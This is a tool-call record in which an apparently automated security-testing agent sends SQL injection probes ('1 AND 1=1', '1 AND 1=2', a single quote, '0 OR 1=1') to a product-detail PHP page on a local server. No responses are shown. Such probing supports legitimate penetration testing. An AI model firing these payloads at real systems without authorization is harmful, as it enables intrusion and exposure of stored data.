# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"id_and_true","params":{"method":"GET","query":{"id":"1 AND 1=1"},"timeout":20,"url":"http://127.0.0.1:8081/sku_product_detail.php"},"reason":"id 数值型布尔真对照","tool_name":"do_http_request"},{"identifier":"id_and_false","params":{"method":"GET","query":{"id":"1 AND 1=2"},"timeout":20,"url":"http://127.0.0.1:8081/sku_product_detail.php"},"reason":"id 数值型布尔假对照","tool_name":"do_http_request"},{"identifier":"id_quote","params":{"method":"GET","query":{"id":"1'"},"timeout":20,"url":"http://127.0.0.1:8081/sku_product_detail.php"},"reason":"id 单引号报错探测","tool_name":"do_http_request"},{"identifier":"id_nonexistent","params":{"method":"GET","query":{"id":"2"},"timeout":20,"url":"http://127.0.0.1:8081/sku_product_detail.php"},"reason":"不存在 id 的阴性基线","tool_name":"do_http_request"},{"identifier":"id_or_true","params":{"method":"GET","query":{"id":"0 OR 1=1"},"timeout":20,"url":"http://127.0.0.1:8081/sku_product_detail.php"},"reason":"恒真条件探测：若未参数化应返回首条记录","tool_name":"do_http_request"}]}
```

